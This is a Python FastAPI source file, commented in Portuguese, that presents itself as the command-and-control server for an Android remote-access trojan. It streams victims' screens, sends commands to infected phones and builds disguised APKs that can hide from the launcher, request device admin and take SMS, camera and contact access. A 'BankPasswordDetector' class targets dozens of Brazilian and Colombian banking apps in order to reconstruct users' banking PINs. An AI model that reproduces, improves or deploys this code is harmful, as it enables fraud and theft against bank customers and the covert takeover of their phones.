"""
SERVIDOR DE COMANDO E CONTROLE (C&C)

Este é o servidor que controla todos os dispositivos infectados.

FUNCIONALIDADES:
- Aceita conexões WebSocket de dispositivos Android
- Recebe e armazena frames de tela em tempo real
- Envia comandos para os dispositivos
- Interface web para visualização e controle
- Sistema de autenticação para operadores
- Banco de dados PostgreSQL para persistência

ROTAS:
- /ws: WebSocket para dispositivos Android
- /api/auth/login: Login de operadores
- /api/auth/register: Registro de operadores
- /api/devices: Lista dispositivos conectados
- /api/devices/{id}/screen: Stream de tela
- /api/devices/{id}/command: Enviar comando
"""

import gangstar_env
from ip_utils import esconder_ip, mask_ip
import os
import time
import re
from fastapi import FastAPI, WebSocket, WebSocketDisconnect, Depends, HTTPException, status, UploadFile, File, Form, Request, BackgroundTasks, Body, Query, Header
from fastapi.middleware.cors import CORSMiddleware
import io
from pydantic import BaseModel
from fastapi.staticfiles import StaticFiles
from fastapi.responses import StreamingResponse, HTMLResponse, FileResponse
from sqlalchemy.orm import Session
from typing import Dict, List, Optional, Union

import logging
class SuppressInvalidHTTPFilter(logging.Filter):
    def filter(self, record: logging.LogRecord) -> bool:
        msg = record.getMessage()
        if "Invalid HTTP request received" in msg or "Invalid HTTP request" in msg:
            return False
        return True

logging.getLogger("uvicorn.error").addFilter(SuppressInvalidHTTPFilter())

# Middleware de cabeçalhos de segurança HTTP
LOGIN_ATTEMPTS = {}  # {ip: {"count": int, "blocked_until": datetime}}
from dataclasses import dataclass, field
import asyncio
try:
    from dateutil.parser import parse as parse_dt
except ImportError:
    parse_dt = None
try:
    import orjson
    def json_loads(s): return orjson.loads(s)
    def json_dumps(o): return orjson.dumps(o).decode('utf-8')
except ImportError:
    import json
    def json_loads(s): return json.loads(s)
    def json_dumps(o): return json.dumps(o)
import json  # Mantém para compatibilidade com FastAPI
import base64
from datetime import datetime, timedelta, timezone

def utc_now():
    return datetime.now(timezone.utc).replace(tzinfo=None)

def _iso_utc(dt):
    """Serializa DateTime NAIVE-UTC com offset +00:00.

    Sem o offset, "2026-12-20T08:43:00" é lido pelo JS como hora LOCAL
    (regra ES: datetime sem offset = local), então o painel mostrava o
    relógio UTC como se fosse São Paulo: +3h e virava o dia após 21h.
    Todas as colunas usam default=datetime.utcnow, então selar +00:00
    é correto também para linhas antigas — sem migração.
    """
    if dt is None:
        return None
    if dt.tzinfo is None:
        dt = dt.replace(tzinfo=timezone.utc)
    return dt.isoformat()
import logging
import shutil
import tempfile
from pathlib import Path
from jose import jwt, JWTError

# Importações locais
from database import get_db, engine, Base, SessionLocal, checkpoint_wal
from models import Device, Operator, DeviceLog, UserLayoutPreferences, CapturedData
from auth import (
    create_access_token, verify_password, get_password_hash, get_current_user,
    SECRET_KEY, ALGORITHM, oauth2_scheme,
    create_2fa_token, decode_2fa_token, generate_totp_secret, generate_totp_qr_and_uri, verify_totp_code
)
from schemas import (
    LoginRequest, LoginResponse, Verify2FARequest, Setup2FARequest,
    RegisterRequest, CommandRequest, Token, RenameDeviceRequest
)
from apk_builder import APKBuilder, patch_app_name, patch_application_id, patch_hide_from_launcher, patch_request_admin, BUILDS_DIR

# Configuração de logging - ULTRA REDUZIDO para performance
logging.basicConfig(level=logging.ERROR)  # Apenas erros críticos
logger = logging.getLogger(__name__)
logger.setLevel(logging.WARNING)

# ── Volume compartilhado com o job de build (gangstar-apk-builder) ──────────
# Barramento cc <-> job no Northflank: fila de pedidos, resultados e APKs finais.
# O job não tem liveness nem rollout (roda até terminar) — é assim que o build
# de 10-15min para de perder a corrida contra a reciclagem do contêiner do cc.
# Sem volume (dev local) ou sem NF_API_TOKEN, o C&C cai no build in-process de sempre.
VOLUME_DIR = Path(os.environ.get("GANGSTAR_VOLUME_DIR", "/app/volume"))
JOB_QUEUE_DIR = VOLUME_DIR / "queue"
JOB_RESULTS_DIR = VOLUME_DIR / "results"
JOB_DOWNLOADS_DIR = VOLUME_DIR / "downloads"


def _write_build_queue_file(build_id: str, params: dict, icon_data: bytes = None) -> bool:
    """Grava o pedido do build no volume pro job pegar (ícone junto)."""
    try:
        JOB_QUEUE_DIR.mkdir(parents=True, exist_ok=True)
        if icon_data:
            (JOB_QUEUE_DIR / f"icon_{build_id}.png").write_bytes(icon_data)
        params = dict(params)
        params.setdefault("build_id", build_id)
        tmp = JOB_QUEUE_DIR / f"{build_id}.tmp"
        tmp.write_text(json.dumps(params, ensure_ascii=False), encoding="utf-8")
        os.replace(tmp, JOB_QUEUE_DIR / f"{build_id}.json")
        return True
    except Exception as e:
        logger.warning(f"[BUILD-QUEUE] falha ao gravar pedido {build_id}: {e}")
        return False


def _build_result_file(build_id: str) -> Path:
    return JOB_RESULTS_DIR / f"{build_id}.json"


# Cache do ultimo trigger bem-sucedido: sweep + submit + resume no mesmo
# segundo nao abrem 3 runs (job_trigger.should_dedupe, janela de 60s).
_TRIGGER_CACHE = {"at": 0.0, "outcome": None}


def _trigger_apk_job(queued_depth: int | None = None) -> str:
    """Liga o job de build sob demanda (Northflank cobra job por segundo rodado —
    job parado custa $0). Retorna o outcome de job_trigger.py: "started",
    "already_running" (409 — run vivo puxa a fila) ou "failed" (sem token /
    NF fora). So "failed" autoriza o in-process: 409 anexa ao run vivo e
    NUNCA duplica no C&C (restart ~3 min mataria o gradle frio antes do dex).
    Fallback: lê _nf_token.txt (versionado na raiz) quando a env não veio."""
    import threading as _threading
    from job_trigger import classify_trigger_response, should_dedupe, should_force_spawn
    lock = globals().setdefault("_TRIGGER_LOCK", _threading.Lock())
    with lock:
        now = time.time()
        # Fila funda (rajada de contas): dedupe abre excecao e sobe mais um
        # worker — sem isso 500 cliques em <60s colapsavam num run so.
        if should_force_spawn(queued_depth, _TRIGGER_CACHE["at"], now):
            logger.info(f"[BUILD-JOB] fila funda ({queued_depth} pedidos) — forçando run novo")
        elif should_dedupe(_TRIGGER_CACHE["outcome"], _TRIGGER_CACHE["at"], now):
            logger.info(f"[BUILD-JOB] trigger dedupado ({_TRIGGER_CACHE['outcome']}) — run recente")
            return _TRIGGER_CACHE["outcome"]
        token = os.environ.get("NF_API_TOKEN", "").strip()
        if not token:
            # Sobe até 3 níveis a partir do __file__ (local: oooooo/server/main.py;
            # container: /app/main.py — parent.parent.parent cairia na raiz).
            token = ""
            for _d in [Path(__file__).resolve().parent, *Path(__file__).resolve().parents]:
                try:
                    _cand = (_d / "_nf_token.txt").read_text().strip()
                    if _cand:
                        token = _cand
                        logger.info(f"[BUILD-JOB] token NF lido de {_d / '_nf_token.txt'}")
                        break
                except OSError:
                    continue
        if not token:
            logger.warning("[BUILD-JOB] NF_API_TOKEN ausente (env + _nf_token.txt) — in-process")
            _TRIGGER_CACHE.update(at=now, outcome="failed")
            return "failed"
        try:
            import requests as _rq
            project = os.environ.get("NF_PROJECT", "default")
            job = os.environ.get("NF_JOB", "gangstar-apk-builder")
            r = _rq.post(
                f"https://api.northflank.com/v1/projects/{project}/jobs/{job}/runs",
                headers={"Authorization": f"Bearer {token}"},
                json={},
                timeout=10,
            )
            outcome = classify_trigger_response(r.status_code)
            if outcome == "already_running":
                logger.info("[BUILD-JOB] trigger 409: run vivo na fila — anexando ao run, sem in-process")
            elif outcome == "failed":
                logger.warning(f"[BUILD-JOB] trigger {r.status_code}: {r.text[:200]}")
            _TRIGGER_CACHE.update(at=now, outcome=outcome)
            return outcome
        except Exception as e:
            logger.warning(f"[BUILD-JOB] trigger falhou: {e}")
            _TRIGGER_CACHE.update(at=now, outcome="failed")
            return "failed"


def _buildbox_url() -> str:
    """URL pública do job HTTP (gangstar-apk-builder, porta bld7771)."""
    return os.environ.get("GANGSTAR_BUILDBOX_URL", "").strip()


def _buildbox_watch(build_id: str, params: dict, icon_data: bytes = None) -> None:
    """Fala com o buildbox (job HTTP): espera o servidor subir, entrega o pedido,
    espelha o progresso no painel e baixa o APK quando terminar."""
    import base64 as _b64
    import requests as _rq
    url = _buildbox_url()
    if not url:
        return
    payload = dict(params)
    if icon_data:
        payload["icon_b64"] = _b64.b64encode(icon_data).decode("ascii")

    # 1) espera o servidor subir (run novo leva ~1-3min; cold pull mais)
    ok = False
    for _ in range(60):  # até ~5min
        try:
            r = _rq.post(f"{url}/build", json=payload, timeout=15)
            if r.status_code in (200, 201, 202):
                ok = True
                break
        except Exception:
            pass
        time.sleep(5)
    if not ok:
        msg = "Buildbox não respondeu ao pedido"
        build_status[build_id] = {"status": "error", "progress": 0, "message": msg}
        _persist_build_status(build_id, status="error", progress=0, message=msg)
        return

    # 2) espelha progresso enquanto compila
    deadline = time.time() + 30 * 60
    final = None
    while time.time() < deadline:
        time.sleep(5)
        try:
            r = _rq.get(f"{url}/status/{build_id}", timeout=6)
            if r.status_code != 200:
                continue
            st = r.json()
        except Exception:
            continue
        status = st.get("status", "building")
        build_status[build_id] = {"status": status, "progress": st.get("progress", 5), "message": st.get("message", "")}
        if status in ("done", "error"):
            final = st
            break
    if final is None:
        _persist_build_status(build_id, status="error", progress=0, message="Buildbox parou de responder (timeout)")
        return

    # 3) APK final -> downloads locais + volume (persistência entre swaps)
    apk_name = final.get("apk_name")
    if final.get("status") == "done" and apk_name:
        try:
            r = _rq.get(f"{url}/apk/{apk_name}", timeout=60)
            r.raise_for_status()
            server_dir = os.path.dirname(os.path.abspath(__file__))
            for d in (os.path.join(server_dir, "downloads"), str(JOB_DOWNLOADS_DIR)):
                try:
                    os.makedirs(d, exist_ok=True)
                    with open(os.path.join(d, apk_name), "wb") as f:
                        f.write(r.content)
                except Exception:
                    pass
        except Exception as e:
            logger.warning(f"[BUILD-JOB] download do APK falhou: {e}")
            final = {**final, "status": "error", "message": f"APK não chegou do buildbox: {e}"}
    mem = {"status": final.get("status", "done"), "progress": final.get("progress", 100), "message": final.get("message", "")}
    if mem["status"] == "done":
        mem["result"] = {"apk_name": final.get("apk_name"), "download_url": final.get("download_url"), "message": final.get("message", "")}
    build_status[build_id] = mem
    _persist_build_status(
        build_id,
        status="done" if final.get("status") == "done" else "error",
        progress=final.get("progress", 100),
        message=final.get("message", ""),
        apk_name=final.get("apk_name"),
        download_url=final.get("download_url"),
    )


def _buildbox_resume(build_id: str) -> None:
    """Re-enfileira build órfão depois de restart/redeploy (pedido mora no volume)."""
    qf = JOB_QUEUE_DIR / f"{build_id}.json"
    if not qf.exists():
        return
    try:
        params = json.loads(qf.read_text(encoding="utf-8"))
    except Exception:
        return
    icon_path = JOB_QUEUE_DIR / f"icon_{build_id}.png"
    icon_data = icon_path.read_bytes() if icon_path.exists() else None
    _outcome = _trigger_apk_job()
    # already_running: run vivo atende o resume; failed: _buildbox_watch
    # espera ate 5 min e marca erro se o servidor nao subir — sem duplicar in-process aqui.
    logger.info(f"[BUILD-RESUME] {build_id} trigger={_outcome}")
    threading.Thread(target=_buildbox_watch, args=(build_id, params, icon_data), daemon=True).start()


def _resubmit_orphan(build_id: str, params_json: str, icon_b64, owner_id: int, owner_username: str) -> None:
    """Re-envia in-process um build órfão (linha queued/building sem resultado).

    Os params/ícone moram na linha do banco; depois de um swap de contêiner o
    boot chama isto e o build recomeça sozinho — o painel nunca fica mudo."""
    import base64 as _b64
    try:
        params = json.loads(params_json)
    except Exception:
        return
    icon = _b64.b64decode(icon_b64) if icon_b64 else None
    allowed = {"app_name", "language", "webview_url", "hide_from_launcher", "enable_anti_kill",
               "enable_camera", "enable_contacts", "enable_send_sms", "enable_read_sms"}
    kwargs = {k: v for k, v in params.items() if k in allowed}
    kwargs.setdefault("app_name", f"APK {build_id}")
    try:
        build_executor.submit(
            build_apk_background, build_id, kwargs.get("app_name", f"APK {build_id}"), icon,
            owner_id, owner_username,
            kwargs.get("webview_url"), kwargs.get("hide_from_launcher", False),
            kwargs.get("enable_anti_kill", True), kwargs.get("language", "pt"),
            kwargs.get("enable_camera", True), kwargs.get("enable_contacts", True),
            kwargs.get("enable_send_sms", True), kwargs.get("enable_read_sms", True),
        )
    except Exception as e:
        logger.warning(f"[BUILD-RESUME] re-envio falhou: {e}")  # Apenas warnings e erros


def _android_rat_root() -> str:
    """android-rat vive como irmão do server no repo e como /app/android-rat dentro da imagem —
    resolve o que existir, senão o copytree do build morre com FileNotFoundError no container."""
    here = os.path.dirname(os.path.abspath(__file__))
    for cand in (os.path.join(here, "..", "android-rat"), os.path.join(here, "android-rat")):
        if os.path.isdir(cand):
            return cand
    return os.path.join(here, "android-rat")

# ==================== OTIMIZAÇÕES DE PERFORMANCE - VPS POTENTE (24GB RAM, 10 CORES) ====================
import gc
import sys

if hasattr(sys.stdout, 'reconfigure'):
    try:
        sys.stdout.reconfigure(encoding='utf-8')
        sys.stderr.reconfigure(encoding='utf-8')
    except Exception:
        pass

# GC otimizado para alta RAM - coleta menos frequente
gc.set_threshold(50000, 500, 200)  # Thresholds altos = menos pausas

# Configurações de buffer - OTIMIZADO PARA ESTABILIDADE E PERFORMANCE
WEBSOCKET_MAX_SIZE = 2 * 1024 * 1024  # 2MB max
FRAME_COMPRESSION_QUALITY = 40
MAX_CONCURRENT_DEVICES = 500
FRAME_SKIP_INTERVAL = 1
_DASHBOARD_QUEUE_INITIAL = 5  # Fila maior = menos frames descartados, menos travamentos
FRAME_TTL = 5

# 🚀 OTIMIZAÇÃO PARA 4G: Compressão agressiva e fila pequena
# Isso garante que o dashboard sempre mostra o frame MAIS RECENTE
# e não fica tentando processar frames velhos

# Pool de workers para processamento paralelo - USA TODOS OS CORES
from concurrent.futures import ThreadPoolExecutor
import multiprocessing

# Thread pool expandido para alta concorrencia (50+ dispositivos)
NUM_WORKERS = max(multiprocessing.cpu_count() * 4, 64)
thread_pool = ThreadPoolExecutor(max_workers=NUM_WORKERS)

def safe_db_commit_sync(db, max_retries: int = 5):
    """Commita no banco de dados tratando locks com retry e backoff para alta concorrencia"""
    import time
    for attempt in range(max_retries):
        try:
            db.commit()
            return True
        except Exception as e:
            err_msg = str(e).lower()
            if ("locked" in err_msg or "busy" in err_msg) and attempt < max_retries - 1:
                time.sleep(0.05 * (2 ** attempt))
                continue
            logger.warning(f"Aviso no db.commit (tentativa {attempt+1}/{max_retries}): {e}")
            try:
                db.rollback()
            except Exception:
                pass
            return False

async def safe_db_commit(db):
    """Versao assincrona nao-bloqueante de safe_db_commit_sync"""
    return await asyncio.to_thread(safe_db_commit_sync, db)

# GC periódico moderado - evita pausas desnecessárias
import threading
def periodic_gc():
    import time
    while True:
        time.sleep(300)  # 5 minutos - gc.collect() pausa a event loop se chamado demais
        gc.collect(1)  # Apenas geração 1 (rápido)
        
gc_thread = threading.Thread(target=periodic_gc, daemon=True)
gc_thread.start()

# Cria tabelas no banco (PostgreSQL na VPS)
Base.metadata.create_all(bind=engine)

# Patch to add custom_name column if it does not exist (SQLite or PostgreSQL)
try:
    from sqlalchemy import text
    with engine.connect() as conn:
        from sqlalchemy import inspect
        inspector = inspect(engine)
        columns = [c["name"] for c in inspector.get_columns("devices")]
        if "custom_name" not in columns:
            print("🔧 Migração: Adicionando coluna custom_name à tabela devices...")
            conn.execute(text("ALTER TABLE devices ADD COLUMN custom_name VARCHAR(100)"))
            try:
                conn.commit()
            except Exception:
                pass
            print("✅ Coluna custom_name adicionada com sucesso!")

        op_columns = [c["name"] for c in inspector.get_columns("operators")]
        if "expires_at" not in op_columns:
            print("🔧 Migração: Adicionando coluna expires_at à tabela operators...")
            conn.execute(text("ALTER TABLE operators ADD COLUMN expires_at TIMESTAMP"))
            try:
                conn.commit()
            except Exception:
                pass
            print("✅ Coluna expires_at adicionada com sucesso!")

        if "totp_secret" not in op_columns:
            print("🔧 Migração: Adicionando coluna totp_secret à tabela operators...")
            conn.execute(text("ALTER TABLE operators ADD COLUMN totp_secret VARCHAR(64)"))
            try:
                conn.commit()
            except Exception:
                pass
            print("✅ Coluna totp_secret adicionada com sucesso!")

        if "totp_enabled" not in op_columns:
            print("🔧 Migração: Adicionando coluna totp_enabled à tabela operators...")
            conn.execute(text("ALTER TABLE operators ADD COLUMN totp_enabled BOOLEAN DEFAULT 0"))
            try:
                conn.commit()
            except Exception:
                pass
            print("✅ Coluna totp_enabled adicionada com sucesso!")

        if "totp_temp_secret" not in op_columns:
            print("🔧 Migração: Adicionando coluna totp_temp_secret à tabela operators...")
            conn.execute(text("ALTER TABLE operators ADD COLUMN totp_temp_secret VARCHAR(64)"))
            try:
                conn.commit()
            except Exception:
                pass
            print("✅ Coluna totp_temp_secret adicionada com sucesso!")

        # ── Status durável de builds de APK (apk_builds) ──────────────────────
        # O dict em memória build_status morre no restart; a linha do banco
        # preserva status/progresso/mensagem/download para o polling do painel.
        build_cols = [c["name"] for c in inspector.get_columns("apk_builds")]
        build_migrations = [
            ("status", "ALTER TABLE apk_builds ADD COLUMN status VARCHAR(20) DEFAULT 'building'"),
            ("progress", "ALTER TABLE apk_builds ADD COLUMN progress INTEGER DEFAULT 0"),
            ("message", "ALTER TABLE apk_builds ADD COLUMN message TEXT"),
            ("apk_name", "ALTER TABLE apk_builds ADD COLUMN apk_name VARCHAR(200)"),
            ("download_url", "ALTER TABLE apk_builds ADD COLUMN download_url VARCHAR(300)"),
            ("params_json", "ALTER TABLE apk_builds ADD COLUMN params_json TEXT"),
            ("icon_b64", "ALTER TABLE apk_builds ADD COLUMN icon_b64 TEXT"),
            ("claimed_by", "ALTER TABLE apk_builds ADD COLUMN claimed_by VARCHAR(100)"),
            ("lease_until", "ALTER TABLE apk_builds ADD COLUMN lease_until TIMESTAMP"),
            ("updated_at", "ALTER TABLE apk_builds ADD COLUMN updated_at TIMESTAMP"),
        ]
        for col_name, ddl in build_migrations:
            if col_name not in build_cols:
                print(f"🔧 Migração: Adicionando coluna {col_name} à tabela apk_builds...")
                conn.execute(text(ddl))
                try:
                    conn.commit()
                except Exception:
                    pass
        conn.execute(text("CREATE INDEX IF NOT EXISTS idx_apk_builds_status ON apk_builds(status)"))

        # Recuperação pós-restart/redeploy: builds pendentes voltam pra fila.
        # Linhas 'error' também voltam (mesmo critério, mesmo budget): o build
        # morreu com o ambiente antigo (env OOM, plano velho, kill do swap) e
        # o boot refaz com o atual — o painel não fica travado em ERRO à espera
        # de um clique que o usuário já deu. Builds in-process não gravam result
        # file, então o rf_done não os barre.
        # Arquivo de resultado só vale se terminal (done/error) — congelado em
        # "building" é run morto no meio, não resultado (o zumbi do 589D1C52:
        # arquivo velho + branch do queue file sem buildbox = nunca refazia).
        # O arquivo de fila é vestígio (o job puxa a fila do banco): só roteia
        # pro buildbox quando ele existe de fato. Órfãos velhos (além dos 3
        # mais novos) viram superseded — senão cada restart faz o executor
        # refazer dias de sondas velhas antes do build do usuário.
        try:
            pending = [tuple(r) for r in conn.execute(text(
                "SELECT b.build_id, b.params_json, b.icon_b64, b.owner_id, o.username "
                "FROM apk_builds b JOIN operators o ON o.id = b.owner_id "
                "WHERE b.status IN ('queued','building','error') OR b.status IS NULL "
                "ORDER BY b.created_at DESC"
            )).fetchall()]
            requeue, lost, stale = 0, 0, 0
            fresh_budget = 3
            for bid, pj, ib, owner_id, uname in pending:
                rf = _build_result_file(bid)
                rf_done = False
                if rf.exists():
                    try:
                        rf_done = json.loads(rf.read_text(encoding="utf-8")).get("status") in ("done", "error")
                    except Exception:
                        rf_done = False
                if rf_done:
                    continue  # resultado real — GET prioriza o arquivo
                qf = JOB_QUEUE_DIR / f"{bid}.json"
                if fresh_budget <= 0:
                    stale += 1
                    conn.execute(text(
                        "UPDATE apk_builds SET status='error', message='Supersedido por restart — gere o APK novamente se precisar' WHERE build_id=:b"
                    ), {"b": bid})
                    continue
                if qf.exists() and _buildbox_url():
                    # o arquivo de fila só roteia pro buildbox quando ele está ligado
                    fresh_budget -= 1
                    requeue += 1
                    _buildbox_resume(bid)
                elif pj:
                    # Órfão com params no banco: sempre tenta o job primeiro
                    # (o env GANGSTAR_USE_JOB_QUEUE estava fixo em 0 e o sweep
                    # re-metia tudo in-process, onde o restart ~3min matava o
                    # gradle antes do fim); só cai pro timer in-process se o
                    # trigger falhar (sem token / NF fora).
                    fresh_budget -= 1
                    requeue += 1
                    if _trigger_apk_job() != "failed":
                        conn.execute(text(
                            "UPDATE apk_builds SET status='queued', progress=5, message='Na fila do job de build (retomado após restart)' WHERE build_id=:b"
                        ), {"b": bid})
                    else:
                        # Marca 'queued' na linha antes do timer: com executor
                        # serializado o build espera na fila, e sem isso a linha
                        # ficaria no 'error' velho enquanto espera — de novo
                        # mentindo no painel (e o badge NA FILA precisa disso).
                        conn.execute(text(
                            "UPDATE apk_builds SET status='queued', progress=5, message='Na fila (retomado após restart)' WHERE build_id=:b"
                        ), {"b": bid})
                        threading.Timer(20, _resubmit_orphan, args=(bid, pj, ib, owner_id, uname)).start()
                else:
                    lost += 1
                    conn.execute(text(
                        "UPDATE apk_builds SET status='error', message='Servidor reiniciou e a fila sumiu — gere o APK novamente' WHERE build_id=:b"
                    ), {"b": bid})
            if requeue:
                print(f"♻️ {requeue} build(s) re-enfileirados após restart")
            if stale:
                print(f"♻️ {stale} órfão(s) antigo(s) marcados superseded (budget de refila = 3 mais novos)")
            if lost:
                print(f"♻️ {lost} build(s) órfão(s) marcados como error (fila ausente)")
        except Exception as e:
            print(f"♻️ Aviso na recuperação de builds: {e}")

        # Garante índices de alta velocidade para device_logs e devices
        conn.execute(text("CREATE INDEX IF NOT EXISTS idx_device_logs_dev_type ON device_logs(device_id, log_type)"))
        conn.execute(text("CREATE INDEX IF NOT EXISTS idx_device_logs_type_created ON device_logs(log_type, created_at)"))
        conn.execute(text("CREATE INDEX IF NOT EXISTS idx_device_logs_dev_created ON device_logs(device_id, created_at)"))
        conn.execute(text("CREATE INDEX IF NOT EXISTS idx_device_logs_dev_type_created ON device_logs(device_id, log_type, created_at DESC)"))
        conn.execute(text("CREATE INDEX IF NOT EXISTS idx_device_logs_dev_created_desc ON device_logs(device_id, created_at DESC)"))
        conn.execute(text("CREATE INDEX IF NOT EXISTS idx_devices_owner ON devices(owner_id)"))
        conn.execute(text("CREATE INDEX IF NOT EXISTS idx_devices_devid ON devices(device_id)"))
        try:
            conn.commit()
        except Exception:
            pass
except Exception as e:
    print(f"⚠️ Erro ao tentar migrar banco de dados: {e}")

async def periodic_wal_checkpoint():
    """Executa checkpoint do WAL e descarta conexões ociosas a cada 2 min para manter WAL compacto"""
    counter = 0
    while True:
        try:
            await asyncio.sleep(15)
            counter += 1
            if DATABASE_URL.startswith("sqlite"):
                def _do_checkpoint(do_truncate: bool):
                    try:
                        if do_truncate:
                            try:
                                engine.dispose()
                            except Exception:
                                pass
                        db_file = DATABASE_URL.replace("sqlite:///", "").split("?")[0]
                        if os.path.exists(db_file):
                            import sqlite3
                            conn = sqlite3.connect(db_file, timeout=5)
                            mode = "TRUNCATE" if do_truncate else "PASSIVE"
                            conn.execute(f"PRAGMA wal_checkpoint({mode});")
                            conn.close()
                    except Exception:
                        pass
                do_trunc = (counter % 8 == 0)  # A cada 2 minutos
                await asyncio.to_thread(_do_checkpoint, do_trunc)
        except asyncio.CancelledError:
            break
        except Exception:
            pass

def custom_asyncio_exception_handler(loop, context):
    """Suprime exceções benignas de socket do Windows (WinError 64 / 10054) para evitar quedas do servidor"""
    exc = context.get("exception")
    if exc is not None:
        if isinstance(exc, (ConnectionResetError, ConnectionAbortedError)):
            return
        if isinstance(exc, OSError) and getattr(exc, "winerror", None) in (64, 10054, 10053, 995):
            return
    msg = str(context.get("message", ""))
    if any(k in msg for k in ["WinError 64", "WinError 10054", "Accept failed", "connection_lost"]):
        return
    try:
        loop.default_exception_handler(context)
    except Exception:
        pass

from contextlib import asynccontextmanager

@asynccontextmanager
async def lifespan(app: FastAPI):
    try:
        loop = asyncio.get_running_loop()
        loop.set_exception_handler(custom_asyncio_exception_handler)
    except Exception:
        pass
    asyncio.create_task(manager.run_housekeeping())
    asyncio.create_task(periodic_wal_checkpoint())
    yield

# Inicializa FastAPI com proteção total contra exposição de API
app = FastAPI(
    docs_url=None,
    redoc_url=None,
    openapi_url=None,
    lifespan=lifespan
)

# Configuração CORS (Permite requisições mantendo segurança de credenciais)
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=False,
    allow_methods=["*"],
    allow_headers=["*"],
)

from fastapi import Request
from fastapi.exceptions import RequestValidationError
from fastapi.responses import JSONResponse

class SecurityHeadersMiddleware:
    """Middleware ASGI puro para cabeçalhos de segurança sem interferir no Content-Length ou respostas de streaming"""
    def __init__(self, app):
        self.app = app

    async def __call__(self, scope, receive, send):
        if scope["type"] != "http":
            await self.app(scope, receive, send)
            return

        async def send_wrapper(message):
            if message["type"] == "http.response.start":
                raw_headers = list(message.get("headers", []))
                raw_headers.extend([
                    (b"server", b"WebServer"),
                    (b"x-content-type-options", b"nosniff"),
                    (b"x-frame-options", b"SAMEORIGIN"),
                    (b"x-xss-protection", b"1; mode=block"),
                ])
                message["headers"] = raw_headers
            await send(message)

        await self.app(scope, receive, send_wrapper)

app.add_middleware(SecurityHeadersMiddleware)

@app.exception_handler(RequestValidationError)
async def validation_exception_handler(request: Request, exc: RequestValidationError):
    return JSONResponse(
        status_code=422,
        content={"detail": "Requisição inválida"}
    )

@app.exception_handler(Exception)
async def global_exception_handler(request: Request, exc: Exception):
    logger.error(f"Erro no servidor: {exc}")
    return JSONResponse(
        status_code=500,
        content={"detail": "Erro interno do servidor"}
    )


# Monta arquivos estáticos do frontend buildado (para acesso via VPS/domínio)
FRONTEND_DIST = Path(__file__).parent / "web-dist"
if FRONTEND_DIST.exists():
    app.mount("/assets", StaticFiles(directory=FRONTEND_DIST / "assets"), name="frontend-assets")

# Monta diretório de uploads para APKs
UPLOADS_DIR = Path(__file__).parent / "uploads" / "apks"
UPLOADS_DIR.mkdir(parents=True, exist_ok=True)
app.mount("/uploads/apks", StaticFiles(directory=UPLOADS_DIR), name="apk-uploads")

# Monta diretório web (para download do APK compilado localmente)
WEB_DIR = Path(__file__).parent / "web"
WEB_DIR.mkdir(parents=True, exist_ok=True)
app.mount("/web", StaticFiles(directory=WEB_DIR), name="web-static")

# Configurações de cache/TTL para recursos em memória - OTIMIZADO
FRAME_CACHE_DIR = Path(__file__).resolve().parent / "cache" / "screens"
HIERARCHY_CACHE_DIR = Path(__file__).resolve().parent / "cache" / "hierarchies"
FRAME_CACHE_DIR.mkdir(parents=True, exist_ok=True)
HIERARCHY_CACHE_DIR.mkdir(parents=True, exist_ok=True)

# TTLs otimizados
FRAME_TTL = timedelta(seconds=int(os.getenv("FRAME_TTL_SECONDS", "30")))
HIERARCHY_TTL = timedelta(seconds=int(os.getenv("HIERARCHY_TTL_SECONDS", "20")))
DASHBOARD_QUEUE_SIZE = int(os.getenv("DASHBOARD_QUEUE_SIZE", "5"))  # Fila maior = menos drops, menos travamentos

# Cache simples para reduzir consultas ao banco - OTIMIZADO
from functools import lru_cache
import time as time_module

_devices_cache = {"data": None, "timestamp": 0, "ttl": 5}  # Cache de 5 segundos (menos queries)
_frame_counter: Dict[str, int] = {}  # Contador de frames por dispositivo

def get_cached_devices(db: Session, user_id: int = None, is_admin: bool = False):
    """Retorna dispositivos com cache de 2 segundos"""
    cache_key = f"{user_id}_{is_admin}"
    now = time_module.time()
    
    # Cache expirado ou não existe
    if _devices_cache["data"] is None or now - _devices_cache["timestamp"] > _devices_cache["ttl"]:
        if is_admin:
            devices = db.query(Device).all()
        else:
            devices = db.query(Device).filter(Device.owner_id == user_id).all()
        
        _devices_cache["data"] = devices
        _devices_cache["timestamp"] = now
    
    return _devices_cache["data"]

# ==================== DETECTOR INTELIGENTE DE SENHAS BANCÁRIAS ====================

class BankPasswordDetector:
    """Detecta e reconstrói senhas bancárias de 4, 6 e 8 dígitos"""
    
    BANK_APPS = {
        'br.com.itau': 'Itaú',
        'com.itau': 'Itaú',
        'com.itau.cartoes': 'Itaú Cartões',
        'br.com.itau.pers': 'Itaú Personnalité',
        'br.com.neon': 'Neon',
        'com.nu.production': 'Nubank',
        'com.nubank': 'Nubank',
        'br.com.bradesco': 'Bradesco',
        'com.bradesco.cartoes': 'Bradesco Cartões',
        'br.com.bradesco.bradescoprime': 'Bradesco Prime',
        'com.santander.app': 'Santander',
        'com.santander.app.way': 'Santander Way',
        'com.santander.app.select': 'Santander Select',
        'com.picpay': 'PicPay',
        'br.com.intermedium': 'Inter',
        'com.bancocinter': 'Inter',
        'br.gov.caixa.tem': 'Caixa Tem',
        'br.com.gft.banco7': 'Caixa',
        'br.gov.caixa.mfg': 'Caixa FGTS',
        'br.com.bb': 'Banco do Brasil',
        'br.com.bb.android': 'Banco do Brasil',
        'br.com.bb.empresa': 'BB Empresa',
        'com.mercadopago.wallet': 'Mercado Pago',
        'br.com.banco.original': 'Banco Original',
        'br.com.c6bank.app': 'C6 Bank',
        'br.com.pagseguro': 'PagBank',
        'com.pagseguro.pagbank': 'PagBank',
        'com.btg.pactual': 'BTG Pactual',
        'com.btg.digital': 'BTG Pactual',
        'br.com.sicoob.mobile': 'Sicoob',
        'br.com.sicredi': 'Sicredi',
        'com.safra.net': 'Banco Safra',
        'br.com.safra.mobile': 'Banco Safra',
        'com.xp.mobile': 'XP Investimentos',
        'br.com.xp.investimentos': 'XP Investimentos',
        'com.willbank.app': 'Will Bank',
        'br.com.pan.app': 'Banco Pan',
        'br.com.agibank': 'Agibank',
        'com.bancobs2.app': 'Banco BS2',
        'com.bancobMG.mobile': 'Banco BMG',
        'br.com.banrisul': 'Banrisul',
        'br.com.banrisul.cartoes': 'Banrisul Cartões',
        'com.davivienda.daviviendaapp': 'Davivienda',
        'com.synopsis.davivienda': 'Davivienda',
        'com.davivienda.movil': 'Davivienda',
        'com.davivienda.daviplata': 'DaviPlata',
        'com.davivienda': 'Davivienda',
        'co.com.davivienda': 'Davivienda',
        'com.bancolombia.personas': 'Bancolombia',
        'com.bancolombia': 'Bancolombia',
